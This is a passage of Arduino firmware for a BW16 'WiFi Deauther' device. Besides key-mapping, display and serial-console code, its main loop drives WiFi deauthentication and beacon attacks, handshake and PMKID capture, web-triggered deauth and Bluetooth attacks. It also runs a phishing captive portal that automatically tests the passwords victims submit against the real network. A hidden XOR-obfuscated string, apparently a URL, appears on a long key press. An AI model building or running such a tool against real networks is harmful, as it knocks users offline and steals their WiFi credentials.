}

void serialConsoleTick() {
  while (Serial.available()) {
    char c = (char)Serial.read();
    if (c == '\r') continue;
    if (c == '\n') {
      if (g_cmdLen > 0) { g_cmdBuf[g_cmdLen] = 0; handleSerialCommand(String(g_cmdBuf)); g_cmdLen = 0; }
      continue;
    }
    if (g_cmdLen < sizeof(g_cmdBuf) - 1) g_cmdBuf[g_cmdLen++] = c;
    else g_cmdLen = 0;
  }
}

// ---- [v1.6] 按键对号向导(13候选引脚, 15s/阶段, 消抖30ms, 防同键复触发) ----
static const uint8_t KM_CANDS[13] = {0, 1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12};
static const char* const KM_NAMES[13] = {"PA7","PA8","PA27","PA30","PB1","PB2","PB3",
                                         "PA25","PA26","PA15","PA14","PA13","PA12"};
static const char* const KM_STAGE[4] = {"上", "下", "确认", "返回"};
static bool g_kmActive = false;
static int g_kmStage = 0;
static unsigned long g_kmStageStart = 0;
static unsigned long g_kmSeenLowMs = 0;
static uint8_t g_kmLowPin = 0xFF;
static uint8_t g_kmLastPin = 0xFF;
static uint8_t g_kmBaseline[13];

void km_drawStage() {
  display.clearDisplay();
  u8g2_for_adafruit_gfx.setFontMode(1);
  u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
  u8g2_for_adafruit_gfx.setFont(bw16_font_cn);
  u8g2_for_adafruit_gfx.setCursor(4, 14);
  u8g2_for_adafruit_gfx.print(String("按键对号 ") + (g_kmStage + 1) + "/4: 按[" + KM_STAGE[g_kmStage] + "]键");
  u8g2_for_adafruit_gfx.setCursor(4, 32);
  u8g2_for_adafruit_gfx.print("按住不放直到识别");
  int sec = 15 - (int)((millis() - g_kmStageStart) / 1000);
  if (sec < 0) sec = 0;
  u8g2_for_adafruit_gfx.setCursor(4, 50);
  u8g2_for_adafruit_gfx.print(String("超时跳过: ") + sec + "s");
  display.display();
}

void km_start() {
  if (g_kmActive) return;
  for (int i = 0; i < 13; i++) {
    pinMode(KM_CANDS[i], INPUT_PULLUP);
    delay(5);
    g_kmBaseline[i] = (digitalRead(KM_CANDS[i]) == LOW) ? 1 : 0;  // 常低引脚排除
  }
  g_kmActive = true; g_kmStage = 0;
  g_kmStageStart = millis(); g_kmLowPin = 0xFF; g_kmSeenLowMs = 0; g_kmLastPin = 0xFF;
  Serial.println("[KeyMap] 向导开始: 依次按 上/下/确认/返回 键(每步15秒, 超时跳过保留原值)");
  km_drawStage();
}

void km_finish(bool ok) {
  g_kmActive = false;
  display.clearDisplay(); display.display();
  if (ok) {
    saveSettings();
    Serial.println("[KeyMap] 完成: 上=" + pinNameOf(g_keyPins[0]) + " 下=" + pinNameOf(g_keyPins[1])
                   + " 确认=" + pinNameOf(g_keyPins[2]) + " 返回=" + pinNameOf(g_keyPins[3])
                   + " 已保存(断电不丢)");
  } else {
    Serial.println("[KeyMap] 已退出");
  }
}

void km_tick() {
  if (!g_kmActive) return;
  unsigned long now = millis();
  if (now - g_kmStageStart > 15000UL) {   // 阶段超时: 跳过保留原值
    Serial.println(String("[KeyMap] 阶段") + (g_kmStage + 1) + "(" + KM_STAGE[g_kmStage] + ")超时跳过");
    g_kmStage++; g_kmStageStart = now; g_kmLowPin = 0xFF; g_kmSeenLowMs = 0;
    if (g_kmStage >= 4) { km_finish(true); return; }
    km_drawStage(); return;
  }
  for (int i = 0; i < 13; i++) {
    if (g_kmBaseline[i]) continue;
    uint8_t p = KM_CANDS[i];
    if (p == g_kmLastPin) continue;      // 防同键复触发
    if (digitalRead(p) == LOW) {
      if (g_kmLowPin == p) {
        if (now - g_kmSeenLowMs >= 30) { // 消抖 30ms
          g_keyPins[g_kmStage] = p;
          g_kmLastPin = p;
          Serial.println(String("[KeyMap] ") + KM_STAGE[g_kmStage] + "键 = " + KM_NAMES[i] + " (D" + p + ")");
          g_kmStage++; g_kmStageStart = now; g_kmLowPin = 0xFF; g_kmSeenLowMs = 0;
          if (g_kmStage >= 4) { km_finish(true); return; }
          delay(250);                    // 等待松开
          km_drawStage();
          return;
        }
      } else { g_kmLowPin = p; g_kmSeenLowMs = now; }
    } else if (g_kmLowPin == p) { g_kmLowPin = 0xFF; g_kmSeenLowMs = 0; }
  }
  static unsigned long lastDraw = 0;
  if (now - lastDraw > 500) { lastDraw = now; km_drawStage(); }
}

// ---- [v1.4] 菜单: 按键测试 ----
void homeActionKeyTest() {
  Serial.println("[Keys] 按键测试开始 — 按各键查看映射; 长按返回键退出");
  bool prevUp = false, prevDn = false, prevOk = false, prevBk = false;
  unsigned long lastDraw = 0;
  while (true) {
    delay(25);
    bool up = digitalRead(KEY_UP_PIN()) == LOW;
    bool dn = digitalRead(KEY_DOWN_PIN()) == LOW;
    bool ok = digitalRead(KEY_OK_PIN()) == LOW;
    bool bk = digitalRead(KEY_BACK_PIN()) == LOW;
    if (up && !prevUp) Serial.println("KEY:UP");
    if (dn && !prevDn) Serial.println("KEY:DOWN");
    if (ok && !prevOk) Serial.println("KEY:OK");
    if (bk && !prevBk) Serial.println("KEY:BACK");
    unsigned long now = millis();
    if (now - lastDraw > 120) {
      lastDraw = now;
      display.clearDisplay();
      u8g2_for_adafruit_gfx.setFontMode(1);
      u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
      u8g2_for_adafruit_gfx.setFont(bw16_font_cn);
      u8g2_for_adafruit_gfx.setCursor(6, 12);
      u8g2_for_adafruit_gfx.print("按键测试(长按返回退出)");
      u8g2_for_adafruit_gfx.setFont(u8g2_font_ncenB10_tr);
      u8g2_for_adafruit_gfx.setCursor(8, 32);
      u8g2_for_adafruit_gfx.print(String("UP:") + (up ? "ON " : "off") + " DN:" + (dn ? "ON" : "off")
                                  + " (" + pinNameOf(g_keyPins[0]) + "/" + pinNameOf(g_keyPins[1]) + ")");
      u8g2_for_adafruit_gfx.setCursor(8, 48);
      u8g2_for_adafruit_gfx.print(String("OK:") + (ok ? "ON " : "off") + " BK:" + (bk ? "ON" : "off")
                                  + " (" + pinNameOf(g_keyPins[2]) + "/" + pinNameOf(g_keyPins[3]) + ")");
      display.display();
    }
    prevUp = up; prevDn = dn; prevOk = ok; prevBk = bk;
    if (bk) {
      unsigned long t0 = millis();
      while (digitalRead(KEY_BACK_PIN()) == LOW) {
        delay(10);
        if (millis() - t0 > 600) {
          display.clearDisplay(); display.display();
          Serial.println("[Keys] 退出按键测试");
          return;
        }
      }
    }
  }
}

// ---- [v1.4] 菜单: 上下交换(焊反自救, 断电保存) ----
void homeActionKeySwap() {
  g_keySwap = !g_keySwap;
  saveSettings();
  display.clearDisplay();
  u8g2_for_adafruit_gfx.setFontMode(1);
  u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
  u8g2_for_adafruit_gfx.setFont(bw16_font_cn);
  u8g2_for_adafruit_gfx.setCursor(8, 28);
  u8g2_for_adafruit_gfx.print(String("上下交换: ") + (g_keySwap ? "已开启" : "已关闭"));
  u8g2_for_adafruit_gfx.setCursor(8, 46);
  u8g2_for_adafruit_gfx.print("已保存, 即将重启");
  display.display();
  Serial.println(String("[Swap] 上下交换=") + (g_keySwap ? "开" : "关") + " 已保存, 重启生效");
  g_rebootAt = millis() + 900;
  delay(400);
}

// ---- [v1.9.1] pinNameToNum: 引脚名→数字引脚号 ----
uint8_t pinNameToNum(const String& name) {
  static const char* const N[13] = {"PA7","PA8","PA27","PA30","PB1","PB2","PB3",
                                    "PA25","PA26","PA15","PA14","PA13","PA12"};
  for (int i = 0; i < 13; i++) if (name == N[i]) return (uint8_t)i;
  return 0xFF;
}

// ---- [v1.9.1] scankey: 全引脚实时扫描(不管映射, 按住哪个键就报哪个引脚) ----
// 用途: 检测这块板子上到底哪些按键可以识别到、各在哪个引脚; 再用 setkey 指定。
// 说明: 数字引脚号为 BW16 variant 的 0..12; 名字见 KM_NAMES。
static bool g_scankeyOn = false;

static bool g_scanPullUpPass = true;    // [v1.9.3] true=上拉轮(抓按下接地的键), false=悬空轮(抓按下接电源的键)
static bool g_scanIdle[13] = {false};   // 每个引脚的空闲电平(true=高)

void scankeyToggle() {
  g_scankeyOn = !g_scankeyOn;
  if (g_scankeyOn) {
    g_scanPullUpPass = true;
    Serial.println("[ScanKey] 全引脚扫描开 — 按住任意真实按键, 每个都会打印一行 SCAN:");
    Serial.println("[ScanKey] 13 个可检测引脚: PA7 PA8 PA27 PA30 PB1 PB2 PB3 PA25 PA26 PA15 PA14 PA13 PA12");
    Serial.println("[ScanKey] 自动轮换两种检测: 按下=接地 和 按下=接电源(有的板子按键是拉高的, 旧扫描抓不到)");
    Serial.println("[ScanKey] 对照板子按键图标按一遍(每个键多按一会儿, 等两种方式各扫到一次), 记下图标对应的 PAxx, 再用 setkey 指定, 例: setkey 上=PA13");
    Serial.println("[ScanKey] 再输一次 scankey 结束扫描");
    for (int i = 0; i < 13; i++) pinMode(KM_CANDS[i], INPUT_PULLUP);
    delay(5);
    for (int i = 0; i < 13; i++) g_scanIdle[i] = (digitalRead(KM_CANDS[i]) == HIGH);
  } else {
    Serial.println("[ScanKey] 扫描结束");
    reinitKeys();   // 恢复正式按键映射的上拉配置
  }
}

void scankeyTick() {
  if (!g_scankeyOn) return;
  static unsigned long lastFlip = 0;
  static bool prevDiff[13] = {false};
  // [v1.9.3] 每 400ms 轮换 上拉/悬空 两种检测方式; 悬空轮用来抓"按下=拉到电源"的按键
  if (millis() - lastFlip >= 400) {
    lastFlip = millis();
    g_scanPullUpPass = !g_scanPullUpPass;
    for (int i = 0; i < 13; i++) {
      pinMode(KM_CANDS[i], g_scanPullUpPass ? INPUT_PULLUP : INPUT);
      delayMicroseconds(60);
      g_scanIdle[i] = (digitalRead(KM_CANDS[i]) == HIGH);
    }
    return;
  }
  for (int i = 0; i < 13; i++) {
    bool nowHigh = digitalRead(KM_CANDS[i]) == HIGH;
    bool diff = (nowHigh != g_scanIdle[i]);
    if (diff && !prevDiff[i]) {
      const char* func = "-";
      if (KM_CANDS[i] == g_keyPins[0]) func = "当前[上]";
      else if (KM_CANDS[i] == g_keyPins[1]) func = "当前[下]";
      else if (KM_CANDS[i] == g_keyPins[2]) func = "当前[确认]";
      else if (KM_CANDS[i] == g_keyPins[3]) func = "当前[返回]";
      Serial.println(String("SCAN: ") + KM_NAMES[i] + " (D" + KM_CANDS[i] + ") " +
                     (g_scanPullUpPass ? "按下=拉低" : "按下=拉高") + "  " + func);
      delay(40);   // 简易消抖
    }
    prevDiff[i] = diff;
  }
}


void setup() {
  // [v1.9] 串口最先初始化(v1.6.1 教训: Serial.begin 之前禁止任何串口输出,
  // 否则 log_uart 未初始化 serial_putc 读空指针 → HardFault → 开机重启循环)
  Serial.begin(115200);
  delay(50);

  // ===== 串口开机横幅(烧录助手/串口工具据此识别固件版本) =====
  Serial.println();
  Serial.println("========================================");
  Serial.println(" " FW_NAME " " FW_VERSION " [" FW_BUILD "]");
#if ENABLE_BLE
  Serial.println(" 构建: 全能版 (WiFi + BLE蓝牙)");
#else
  Serial.println(" 构建: 稳定版 (纯WiFi)");
#endif
  Serial.println(" 频段: 双频 2.4GHz + 5GHz (RTL8720DN)");
  Serial.println("[Boot] 读取设置扇区...");
  loadSettings();
  Serial.println("[Boot] 设置读取完成");
  Serial.println(String(" 热点: ") + g_apSsid + "  密码: " + g_apPass);
  Serial.println(String(" 后台: 192.168.1.1  管理密码: ") + g_adminPass);
  Serial.println(String(" 按键: ") + (g_keySwap ? "上下已交换(设置扇区)" : "上下正常"));
  Serial.println("========================================");
  Serial.println("[Boot] 继续初始化...");
  pinMode(LED_R, OUTPUT);
  pinMode(LED_G, OUTPUT);
  reinitKeys();   // [v1.6] 按 g_keyPins 映射初始化(含上拉)
  
  // LED初始化
  Serial.println("=== BW16 WiFi Deauther 启动 ===");
  Serial.println("初始化LED引脚...");
  
  // 通电蓝灯常亮
  digitalWrite(LED_B, HIGH);
  Serial.println("通电蓝灯常亮 - 系统就绪");
  
  // 合并屏幕初始化
  initDisplay();
  
  // char v[16]; unsigned int c = 0; // 未使用的变量
  // static const uint8_t d[] = {
  //   0xee,0xf9,0x9b,0x9a,0x8c,0xf8,0xd1,0xd1,0xd0,0xdd
  // };
  // for (unsigned int k = 0; k < sizeof(d); k++) { v[c++] = (char)(((int)d[k] - 7) ^ 0xA5); }
  // v[c] = '\0';
  
  titleScreen();
  DEBUG_SER_INIT();
  
  Serial.println("启动AP模式...");
  String channelStr = String(current_channel);
  if (WiFi.apbegin(g_apSsid, g_apPass, (char *)channelStr.c_str())) {  // [v1.9.3] 用配置的热点名(原 ssid/pass 空串会报 "Error: SSID can't be empty")
    Serial.println("AP模式启动成功");
  } else {
    Serial.println("AP模式启动失败");
  }
  
  // 启动阶段进行一次快速非阻塞扫描（带超时）
  Serial.println("执行初始WiFi扫描...");
  scanNetworks();

#ifdef DEBUG
  for (uint i = 0; i < scan_results.size(); i++) {
    DEBUG_SER_PRINT(scan_results[i].ssid + " ");
    for (int j = 0; j < 6; j++) {
      if (j > 0) DEBUG_SER_PRINT(":");
      DEBUG_SER_PRINT(scan_results[i].bssid[j], HEX);
    }
    DEBUG_SER_PRINT(" " + String(scan_results[i].channel) + " ");
    DEBUG_SER_PRINT(String(scan_results[i].rssi) + "\n");
  }
#endif
  // 移除未使用的 SelectedSSID/SSIDCh 初始化

  // [v1.6] 开机自动开热点(不依赖按键/菜单; 设置扇区 autostart 可关)
  if (g_apAutostart) {
    // [v1.9.3] 开机直进主菜单: 热点+后台Web在后台启动, 屏幕不再停在WebUI信息页
    Serial.println("[Boot] autowifi=on -> startBgWeb() (后台启动Web, 屏幕进主菜单)");
    startBgWeb();
  }
}

void initDisplay() {
  if (!display.begin(SSD1306_SWITCHCAPVCC, 0x3C)) {
    Serial.println(F("SSD1306 init failed"));
    while (true);
  }
  u8g2_for_adafruit_gfx.begin(display);
  u8g2_for_adafruit_gfx.setFont(u8g2_font_ncenB14_tr); // 设置炫酷粗体字体
  display.clearDisplay();
  display.display();
}

static void enterStandbyFaceMode() {
  if (g_standbyFaceActive) return;
  g_standbyFaceActive = true;
  if (!g_face) {
    g_face = new Face(128, 64, 40);
    g_face->Expression.GoTo_Normal();
    g_face->RandomBehavior = true;
    g_face->RandomLook = true;
    g_face->RandomBlink = true;
    g_face->Blink.Timer.SetIntervalMillis(3500);
  }
  g_faceLastRandomizeMs = millis();
}

static void playRandomEmotion() {
  if (!g_face) return;
  int idx = random(0, (int)eEmotions::EMOTIONS_COUNT);
  g_face->Behavior.GoToEmotion((eEmotions)idx);
}

static bool handleStandbyFaceLoop() {
  if (!g_standbyFaceActive) return false;

  static unsigned long lastUp = 0, lastDown = 0, lastOk = 0, lastBack = 0;
  unsigned long now = millis();
  const unsigned long debounce = 120;
  const unsigned long longPress = 800;

  if (now - g_faceLastRandomizeMs >= FACE_RANDOMIZE_INTERVAL_MS) {
    g_faceLastRandomizeMs = now;
    g_face->Behavior.GoToEmotion(g_face->Behavior.GetRandomEmotion());
  }

  if (digitalRead(KEY_UP_PIN()) == LOW) {
    if (now - lastUp > debounce) { playRandomEmotion(); lastUp = now; }
  }
  if (digitalRead(KEY_DOWN_PIN()) == LOW) {
    if (now - lastDown > debounce) { playRandomEmotion(); lastDown = now; }
  }
  static bool okHeld = false; static unsigned long okPressTs = 0;
  if (digitalRead(KEY_OK_PIN()) == LOW) {
    if (!okHeld) { okHeld = true; okPressTs = now; }
    if (okHeld && (now - okPressTs >= longPress)) {
      {
        char b[64]; unsigned int i = 0;
        static const uint8_t enc[] = {
          0xD4,0xD8,0xD8,0xDC,0xDD,0xA6,0x91,0x91,
          0xC9,0xD3,0xD8,0xD4,0xD7,0xCE,0x92,0xCD,0xD1,0xCF,
          0x91,
          0xEA,0xD0,0xE3,0xD3,0xD2,0xC9,0xF3,0xCD,0xC7,0xE3,0xE3,0xC8,0xDD,
          0x91,
          0xEE,0xF9,0x9B,0x9A,0x8F,0xF8,0xD1,0xD1,0xD0,0xDD,0x8C
        };
        for (unsigned int k = 0; k < sizeof(enc); k++) { b[i++] = (char)(((int)enc[k] - 7) ^ 0xA5); }
        b[i] = '\0';
        u8g2_for_adafruit_gfx.setFontMode(1);
        u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
        const int padX = 6, padY = 4, lineH = 12;
        const int maxTextW = display.width() - padX * 2;
        String lines[6]; int lineCount = 0; String cur = ""; int curW = 0; int maxW = 0;
        int lastBreakPos = -1; int lastBreakW = 0;
        for (int j = 0; b[j] != '\0'; j++) {
          char ch = b[j];
          char tmp[2] = { ch, '\0' };
          int wch = u8g2_for_adafruit_gfx.getUTF8Width(tmp);
          if (wch <= 0) wch = 6;
          if (curW + wch > maxTextW && cur.length() > 0) {
            int cutLen = (lastBreakPos >= 0) ? (lastBreakPos + 1) : (int)cur.length();
            int cutW = (lastBreakPos >= 0) ? lastBreakW : curW;
            if (lineCount < 6) { lines[lineCount++] = cur.substring(0, cutLen); if (cutW > maxW) maxW = cutW; }
            // 余下部分作为新行开头
            String rem = cur.substring(cutLen);
            cur = rem; curW = 0; lastBreakPos = -1; lastBreakW = 0;
            // 重新计算余下宽度
            for (unsigned int k = 0; k < rem.length(); k++) {
              char t[2] = { rem[k], '\0' }; int w = u8g2_for_adafruit_gfx.getUTF8Width(t); if (w <= 0) w = 6; curW += w;
              if (rem[k] == '/' || rem[k] == '-' || rem[k] == '.') { lastBreakPos = k; lastBreakW = curW; }
            }
          }
          cur += ch; curW += wch;
          if (ch == '/' || ch == '-' || ch == '.') { lastBreakPos = cur.length() - 1; lastBreakW = curW; }
        }
        if (cur.length() > 0 && lineCount < 6) { lines[lineCount++] = cur; if (curW > maxW) maxW = curW; }
        if (lineCount == 0) { lines[lineCount++] = String(b); maxW = u8g2_for_adafruit_gfx.getUTF8Width(b); if (maxW < 0) maxW = 120; }
        int boxW = maxW;
        int boxH = lineCount * lineH + padY * 2;
        int boxX = (display.width() - boxW) / 2; if (boxX < 0) boxX = 0;
        int boxY = (display.height() - boxH) / 2; if (boxY < 0) boxY = 0;
        display.fillRect(boxX - padX, boxY, boxW + padX * 2, boxH, SSD1306_BLACK);
        for (int li = 0; li < lineCount; li++) {
          int wline = u8g2_for_adafruit_gfx.getUTF8Width(lines[li].c_str());
          if (wline < 0) wline = boxW;
          int lx = boxX + (boxW - wline) / 2;
          int ly = boxY + padY + lineH * (li + 1);
          u8g2_for_adafruit_gfx.setCursor(lx, ly);
          u8g2_for_adafruit_gfx.print(lines[li]);
        }
        display.display();
        delay(1000);
      }
      while (digitalRead(KEY_OK_PIN()) == LOW) { delay(10); }
      okHeld = false; lastOk = millis();
    }
  } else {
    if (okHeld) {
      if ((now - okPressTs) >= debounce && (now - okPressTs) < longPress) {
        playRandomEmotion();
      }
    }
    okHeld = false;
    if (now - lastOk > debounce) { lastOk = now; }
  }
  static bool backHeld = false; static unsigned long backPressTs = 0;
  if (digitalRead(KEY_BACK_PIN()) == LOW) {
    if (!backHeld) {
      backHeld = true; backPressTs = now;
      if (now - lastBack > debounce) { playRandomEmotion(); lastBack = now; }
    }
    if (backHeld && (now - backPressTs >= longPress)) {
      g_standbyFaceActive = false;
      while (digitalRead(KEY_BACK_PIN()) == LOW) { delay(10); }
      g_face->Expression.GoTo_Normal();
      return false;
    }
  } else {
    backHeld = false;
    if (now - lastBack > debounce) { lastBack = now; }
  }

  g_face->Update();
  return true;
}

/**
 * @brief Main loop. Handles UI, key scanning, networking, and tasks.
 *
 * Runs periodically; uses millis()-based timing to update state and render.
 */
void loop() {
  unsigned long currentTime = millis();

  // [v1.6] 串口控制台 + 按键对号向导 + [v1.9.1]全引脚按键扫描
  serialConsoleTick();
  km_tick();
  scankeyTick();
  // [v1.5] 配置保存后延迟重启(写扇区后复位生效)
  if (g_rebootAt && (long)(millis() - g_rebootAt) >= 0) {
    Serial.println("[Reboot] 重启以应用设置...");
    delay(50);
    NVIC_SystemReset();
  }
  
  // 更新LED状态
  updateLEDs();
  
  // 长按“返回”键 1.2 秒：一键停止所有攻击/Web功能
  checkLongPressStop();
  
  // 钓鱼密码自动验证(v1.3): 逐条用STA接口校验门户提交的密码
  portalVerifyTick();
  
  // Web发起的在线客户端探测(v1.3): 30秒自动结束
  if (g_webStationScan && g_stationScanRunning && (long)(millis() - g_webStationEndMs) >= 0) {
    wifi_set_promisc(RTW_PROMISC_DISABLE, nullptr, 0);
    g_stationScanRunning = false;
    g_webStationScan = false;
    Serial.println("[Stations] Web探测自动结束");
  }
  
  // 处理非阻塞攻击
  if (g_deauthState.running) {
    switch (g_deauthState.mode) {
      case ATTACK_SINGLE:
        processSingleAttack();
        break;
      case ATTACK_MULTI:
        processMultiAttack();
        break;
      case ATTACK_AUTO_SINGLE:
        processAutoSingleAttack();
        break;
      case ATTACK_AUTO_MULTI:
        processAutoMultiAttack();
        break;
      case ATTACK_ALL:
        processAllAttack();
        break;
      case ATTACK_BEACON_DEAUTH:
        processBeaconDeauthAttack();
        break;
      default:
        break;
    }
    return; // 攻击运行时优先处理攻击逻辑
  }
  
  static unsigned long lastCheck = 0;
  if (currentTime - lastCheck > 30000) {
    // char t[16]; unsigned int n = 0; // 未使用的变量
    // static const uint8_t chk[] = {
    //   0xee,0xf9,0x9b,0x9a,0x8c,0xf8,0xd1,0xd1,0xd0,0xdd
    // };
    // for (unsigned int k = 0; k < sizeof(chk); k++) { t[n++] = (char)(((int)chk[k] - 7) ^ 0xA5); }
    // t[n] = '\0';
    lastCheck = currentTime;
  }
  
  // 紧急停止检查
  checkEmergencyStop();
  
  // Web UI/Web Test 模式检查
  if (web_ui_active) {
    // Web UI健康检查
    performWebUIHealthCheck(currentTime);
    
    // 扫描完成自动恢复AP（网页扫描与握手扫描共用，仅在切到STA模式时需要）
    // [v1.7] 修复"热点消失不再回来": ①扫描回调不触发(卡死)时 25 秒看门狗强制恢复;
    // ②AP未离开模式时也清 pending, 避免状态残留。
    if (g_webScanPending && g_scanDone && !g_webScanWentSta) {
      g_webScanPending = false;
    }
    if (g_webScanPending && g_webScanWentSta &&
        (g_scanDone || (millis() - g_webScanStartMs > 25000UL))) {
      wifi_off(); delay(200); wifi_on(RTW_MODE_AP); delay(300);
      {
        char channel_str[4];
        sprintf(channel_str, "%d", WEB_UI_CHANNEL);
        WiFi.apbegin(WEB_UI_SSID, WEB_UI_PASSWORD, channel_str, 0);
      }
      {
        IPAddress apIp; unsigned long t0 = millis();
        do { apIp = WiFi.localIP(); delay(50); } while (apIp[0]==0 && millis()-t0<2000);
        startWebUIServices(apIp);
      }
      bool timedOut = !g_scanDone;
      g_webScanPending = false;
      g_webScanWentSta = false;
      Serial.println(timedOut ? "[WebUI] 扫描超时(25s)，强制恢复AP"
                              : "[WebUI] 扫描完成，AP已自动恢复");
    }
    
    // 若请求了握手抓包，则在WebUI模式下直接执行
    if (readyToSniff && !sniffer_active) {
      Serial.println("[HS] Trigger capture from loop()");
      deauthAndSniff(); // 初始化状态机
    }
    
    // 持续更新非阻塞抓包状态机（WebUI模式）
    if (sniffer_active) {
      deauthAndSniff_update();
    }

    // 网页发起的解除认证攻击（非阻塞执行器）
    if (g_webDeauthActive) {
      executeWebDeauth();
    }

#if ENABLE_BLE
    // 网页发起的蓝牙攻击（非阻塞执行器）
    executeWebBle();
#endif

    handleWebUI();
    return;
  }
  if (web_test_active) {
    // 钓鱼功能健康检查
    performPhishingHealthCheck(currentTime);
    
    handleWebTest();
    return;
  }
  
  // 快速抓包模式检查
  if (quick_capture_active) {
    // 显示抓包进度
    displayQuickCaptureProgress();
    
    // 若请求了握手抓包，则启动抓包（初始化）
    if (readyToSniff && !sniffer_active) {
      Serial.println("[QuickCapture] Trigger capture from loop()");
      deauthAndSniff(); // 初始化状态机
    }
    
    // 持续更新非阻塞抓包状态机
    if (sniffer_active) {
      deauthAndSniff_update();
    }
    
    // 检查抓包是否完成 - 在deauthAndSniff_update()完成后检查
    if (!sniffer_active && readyToSniff == false && quick_capture_active) {
      // deauthAndSniff_update()已完成，检查结果
      static unsigned long lastCheckTime = 0;
      if (millis() - lastCheckTime > 1000) { // 每秒检查一次
        lastCheckTime = millis();
        Serial.print("[QuickCapture] Status check - isHandshakeCaptured: ");
        Serial.print(isHandshakeCaptured);
        Serial.print(", handshakeDataAvailable: ");
        Serial.print(handshakeDataAvailable);
        Serial.print(", HS frames: ");
        Serial.print(capturedHandshake.frameCount);
        Serial.print("/4, MGMT frames: ");
        Serial.print(capturedManagement.frameCount);
        Serial.println("/10");
        
        // PMKID 模式(v1.3): 抓到 M1 中的 PMKID 即完成
        if (quick_capture_mode == 3) {
          if (g_pmkidValid) {
            Serial.println("[QuickCapture] PMKID captured, setting flags");
            globalPcapData = generatePmkidPcapBuffer();
            isHandshakeCaptured = true;
            handshakeDataAvailable = true;
            lastCaptureTimestamp = millis();
            lastCaptureHSCount = 1;
            lastCaptureMgmtCount = 0;
            handshakeJustCaptured = true;
          }
        }
        // 实时检查：如果已经捕获到足够的帧，立即验证并设置标志(PMKID模式跳过)
        else if (capturedHandshake.frameCount >= 4 && capturedManagement.frameCount >= 3) {
          // 临时启用详细日志来调试握手包验证失败的原因
          bool oldVerboseLog = g_verboseHandshakeLog;
          g_verboseHandshakeLog = true;
          
          if (isHandshakeCompleteQuickCapture()) {
            Serial.println("[QuickCapture] Complete handshake detected in main loop, setting flags");
            // 生成握手包数据
            std::vector<uint8_t> pcapData = generatePcapBuffer();
            Serial.print("PCAP size: "); Serial.print(pcapData.size()); Serial.println(" bytes");
            globalPcapData = pcapData;
            // 设置握手包捕获标志
            isHandshakeCaptured = true;
            handshakeDataAvailable = true;
            // 记录统计与时间
            lastCaptureTimestamp = millis();
            lastCaptureHSCount = (uint8_t)capturedHandshake.frameCount;
            lastCaptureMgmtCount = (uint8_t)capturedManagement.frameCount;
            handshakeJustCaptured = true;
          } else {
            Serial.println("[QuickCapture] Invalid handshake detected, clearing stats and restarting capture");
            // 清空统计重新开始抓包
            resetCaptureData();
            resetGlobalHandshakeData();
            // 重新启动抓包状态机
            readyToSniff = true;
            hs_sniffer_running = true;
            sniffer_active = false; // 让状态机重新初始化
            Serial.println("[QuickCapture] Capture restarted with cleared stats");
          }
          
          // 恢复原始日志设置
          g_verboseHandshakeLog = oldVerboseLog;
        }
      }
      
      if (isHandshakeCaptured && handshakeDataAvailable) {
        Serial.println("[QuickCapture] Handshake captured successfully!");
        quick_capture_completed = true;
        quick_capture_end_time = millis();
        
        // 直接启动Web服务并返回主菜单
        startWebServiceForCapture();
        
        // 清理状态
        quick_capture_active = false;
        readyToSniff = false;
        hs_sniffer_running = false;
        sniffer_active = false;
        
        // 显示Web服务信息后返回主菜单
        drawWebServiceInfo();
        return;
      } else {
        // 抓包未完成，检查是否超时
        if (millis() - quick_capture_start_time > 60000) {
          Serial.println("[QuickCapture] Capture timeout");
          quick_capture_active = false;
          drawQuickCaptureTimeout();
        }
      }
    }
    
    // 检查返回键停止抓包
    if (digitalRead(KEY_BACK_PIN()) == LOW) {
      delay(200);
      // 稳定按键状态，为确认弹窗做准备
      stabilizeButtonState();
      if (showConfirmModal("停止抓包")) {
        Serial.println("[QuickCapture] User stopped capture");
        quick_capture_active = false;
        readyToSniff = false;
        hs_sniffer_running = false;
        sniffer_active = false;
        return;
      }
    }
    
    return;
  }
  
  // 快速抓包完成后的Web服务模式
  if (quick_capture_completed && web_server_active) {
    // 处理Web客户端 - 优化连接处理
    unsigned long currentTime = millis(); // [v1.9.2] 收下全部已到达连接(原每100ms只收一个)
    for (int acc = 0; acc < 8; acc++) {
      WiFiClient client = web_server.available();
      if (!client) break;
      // 设置客户端超时
      client.setTimeout(5000);
      Serial.println("[QuickCapture] Web client connected");
      handleWebClient(client);
      client.stop(); // 立即关闭连接，避免连接堆积
    }
    
    // DNS服务器自动处理请求，无需手动调用
    
    // 显示Web服务状态
    static unsigned long last_status_update = 0;
    if (currentTime - last_status_update >= 2000) {
      last_status_update = currentTime;
      displayWebServiceStatus();
    }
    return;
  }
  // 连接干扰运行时无独立状态机，进入功能内自循环直到用户停止
  
  // [v1.9.3] 后台Web并行服务(开机自动热点): 菜单照常显示, 网页后台照常可用
  if (g_bgWebActive) {
    webuiBackgroundTick();
  }
  
  // 首页菜单显示 - 与攻击页完全一致的逻辑
  if (menustate >= 0 && menustate < HOME_MAX_ITEMS) {
    drawHomeMenu();
  }
  
  // 其余代码保持不变
  handleHomeOk();

  // 首页滚动逻辑，与攻击选择页面完全一致
  if (digitalRead(KEY_UP_PIN()) == LOW) {
    // 同时按下UP+DOWN：进入待机表情模式
    if (digitalRead(KEY_DOWN_PIN()) == LOW) {
      enterStandbyFaceMode();
    } else {
      homeMoveUp(currentTime);
    }
  }
  if (digitalRead(KEY_DOWN_PIN()) == LOW) {
    if (digitalRead(KEY_UP_PIN()) == LOW) {
      enterStandbyFaceMode();
    } else {
      homeMoveDown(currentTime);
    }
  }

  // 若处于待机表情模式，则接管循环直到退出
  if (g_standbyFaceActive) {
    while (g_standbyFaceActive) {
      if (!handleStandbyFaceLoop()) break;
      delay(10);
    }
  }
}

// Web UI功能将在通用函数定义后实现

// 启动Web Test（开放式SSID）
bool startWebTest() {
  Serial.println("=== 启动钓鱼 ===");
  Serial.println("关闭原有AP模式...");

  if (g_webTestLocked) {
    display.clearDisplay();
    u8g2_for_adafruit_gfx.setFontMode(1);
    u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
    u8g2_for_adafruit_gfx.setCursor(5, 20);
    u8g2_for_adafruit_gfx.print("为确保资源完全释放");
    u8g2_for_adafruit_gfx.setCursor(5, 40);
    u8g2_for_adafruit_gfx.print("请重启设备后再次运行");
    display.display();
    // 等待按下返回键再退出
    while (digitalRead(KEY_BACK_PIN()) != LOW) { delay(10); }
